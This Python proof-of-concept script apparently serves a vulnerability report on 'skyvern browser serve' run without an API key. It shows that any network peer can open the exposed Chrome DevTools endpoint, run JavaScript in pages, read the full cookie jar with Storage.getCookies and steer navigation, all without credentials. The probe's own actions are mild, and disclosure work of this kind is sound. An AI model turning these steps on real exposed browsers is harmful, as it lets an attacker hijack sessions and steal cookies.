#!/usr/bin/env python3
"""SKY-CDP-01 real-CLI probe.

Runs against a machine that started the real command:

    skyvern browser serve            # no --api-key

It does what a LAN peer does: reads /json/list with no credential, opens the
CDP WebSocket through the proxy, loads a page from this script's own web
server, sets a harmless test cookie, reads the cookie jar back, and changes the
page title. No real profile data is touched.

Exits 0 only if every step works with no credential.

Usage: real_cli_probe.py <host> [port]
"""

from __future__ import annotations

import asyncio
import json
import socket
import sys
import urllib.request

import aiohttp
from aiohttp import web

COOKIE = "sky_cdp_01=owned"


def free_port() -> int:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        s.bind(("0.0.0.0", 0))
        return s.getsockname()[1]
    finally:
        s.close()


def http_json(url: str) -> tuple[int, object]:
    try:
        with urllib.request.urlopen(url, timeout=5) as r:  # noqa: S310 - probe target is given by the user
            return r.status, json.loads(r.read().decode())
    except Exception as e:  # noqa: BLE001
        return 0, str(e)


async def attacker_site(port: int) -> web.AppRunner:
    app = web.Application()

    async def index(_: web.Request) -> web.Response:
        return web.Response(text="<title>before</title>page one", content_type="text/html")

    async def after(_: web.Request) -> web.Response:
        return web.Response(text="<title>after</title>page two", content_type="text/html")

    app.router.add_get("/", index)
    app.router.add_get("/after", after)
    runner = web.AppRunner(app)
    await runner.setup()
    await web.TCPSite(runner, "0.0.0.0", port).start()
    return runner


async def run(host: str, port: int) -> int:
    base = f"http://{host}:{port}"
    failures = 0

    code, body = http_json(f"{base}/json/version")
    browser = body.get("Browser") if isinstance(body, dict) else None
    if code == 200 and browser:
        print(f"PASS 1: GET /json/version -> 200 {browser!r}, no x-api-key")
    else:
        print(f"FAIL 1: /json/version -> {code} {body!r}")
        return 1

    code, targets = http_json(f"{base}/json/list")
    ws_url = ""
    if code == 200 and isinstance(targets, list) and targets:
        page = next((t for t in targets if t.get("type") == "page"), targets[0])
        ws_url = page.get("webSocketDebuggerUrl", "")
        print(f"PASS 2: GET /json/list -> 200, {len(targets)} target(s), no x-api-key")
        print(f"        attacker gets: {ws_url}")
    else:
        print(f"FAIL 2: /json/list -> {code} {targets!r}")
        return 1

    site_port = free_port()
    site = await attacker_site(site_port)
    origin = f"http://{host}:{site_port}"

    try:
        async with aiohttp.ClientSession() as session:
            try:
                ws = await session.ws_connect(ws_url)
            except Exception as e:  # noqa: BLE001
                print(f"FAIL 3: WebSocket upgrade failed: {e}")
                return 1
            print("PASS 3: /devtools WebSocket upgraded with no credential")

            seq = 0

            async def call(method: str, params: dict | None = None) -> dict:
                nonlocal seq
                seq += 1
                await ws.send_str(json.dumps({"id": seq, "method": method, "params": params or {}}))
                while True:
                    msg = await asyncio.wait_for(ws.receive(), timeout=10)
                    if msg.type != aiohttp.WSMsgType.TEXT:
                        raise RuntimeError(f"unexpected frame {msg.type}")
                    data = json.loads(msg.data)
                    if data.get("id") == seq:
                        if "error" in data:
                            raise RuntimeError(data["error"])
                        return data

            try:
                await call("Page.enable")
                await call("Runtime.enable")
                await call("Page.navigate", {"url": origin + "/"})
                await asyncio.sleep(2)

                res = await call("Runtime.evaluate", {"expression": "document.title", "returnByValue": True})
                result = res.get("result", {})
                if result.get("exceptionDetails"):
                    print(f"FAIL 4: evaluate error {result['exceptionDetails'].get('text')!r}")
                    return 1
                title = result.get("result", {}).get("value")
                if title == "before":
                    print("PASS 4: Runtime.evaluate ran in the page (title='before')")
                else:
                    print(f"FAIL 4: unexpected title {title!r}")
                    failures += 1

                # Harmless test cookie on our own origin, then read the jar back.
                await call(
                    "Runtime.evaluate",
                    {"expression": f"document.cookie='{COOKIE}; path=/'", "returnByValue": True},
                )
                await asyncio.sleep(0.5)
                jar = await call("Storage.getCookies")
                cookies = jar.get("result", {}).get("cookies", [])
                names = [c.get("name") for c in cookies]
                if "sky_cdp_01" in names:
                    print(f"PASS 5: Storage.getCookies returned the test cookie ({len(cookies)} cookie(s) in the jar)")
                else:
                    print(f"FAIL 5: test cookie absent, jar names: {names}")
                    failures += 1

                await call("Page.navigate", {"url": origin + "/after"})
                await asyncio.sleep(2)
                title = await call("Runtime.evaluate", {"expression": "document.title", "returnByValue": True})
                value = title.get("result", {}).get("result", {}).get("value")
                if value == "after":
                    print("PASS 6: Page.navigate changed the page (title='after')")
                else:
                    print(f"FAIL 6: navigation did not take: {value!r}")
                    failures += 1
            finally:
                await ws.close()
    finally:
        await site.cleanup()

    print(f"RESULT: {failures} failure(s)")
    if failures == 0:
        print("REAL CLI PROOF: a network peer read cookies and drove the served Chrome with no credential")
        return 0
    return 1


if __name__ == "__main__":
    if len(sys.argv) < 2:
        print(__doc__.strip())
        raise SystemExit(2)
    raise SystemExit(asyncio.run(run(sys.argv[1], int(sys.argv[2]) if len(sys.argv) > 2 else 9222)))
